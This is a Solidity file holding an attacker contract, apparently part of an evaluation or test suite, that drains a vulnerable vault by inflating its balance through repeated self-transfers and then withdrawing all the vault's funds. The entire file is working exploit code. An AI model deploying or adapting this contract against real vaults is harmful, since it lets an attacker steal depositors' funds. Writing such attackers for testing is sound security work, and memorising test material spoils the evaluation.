// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

interface IVulnerableVault {
    function balanceOf(address account) external view returns (uint256);
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function transfer(address to, uint256 amount) external;
}

/// @notice Evaluator test attacker: inflates its own vault balance with self-transfers, then
///         withdraws everything the vault holds and keeps it.
contract VaultDrainer {
    IVulnerableVault public immutable vault;

    constructor(IVulnerableVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        uint256 total = address(vault).balance;
        while (vault.balanceOf(address(this)) < total) {
            vault.transfer(address(this), vault.balanceOf(address(this)));
        }
        vault.withdraw(total);
    }

    receive() external payable {}
}
